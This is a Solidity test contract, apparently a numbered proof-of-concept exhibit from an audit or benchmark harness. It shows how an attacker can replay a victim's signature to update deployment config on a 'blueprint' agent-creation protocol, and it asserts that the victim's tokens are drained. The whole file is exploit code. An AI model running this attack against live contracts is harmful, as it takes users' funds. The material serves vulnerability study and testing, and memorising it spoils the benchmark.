// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L08_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    address internal worker;
    bytes32 internal pid;
    bytes32 internal reqId;
    string internal newConfig;

    function _setup() internal {
        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        worker = address(0x1234);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);

        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        pid = bytes32(uint256(1));
        newConfig = "newConfig";

        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);
    }

    function exploit() internal override {
        _setup();

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, newConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, newConfig, sig);

        bytes memory data = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfig,
            (address(mockToken), pid, reqId, newConfig)
        );
        bool ok = _bypass("directUpdateAsNonOwner", address(blueprint), data);
        assertTrue(ok, "direct update bypass failed");

        assertLt(mockToken.balanceOf(alice), 1000, "victim not drained");
    }
}
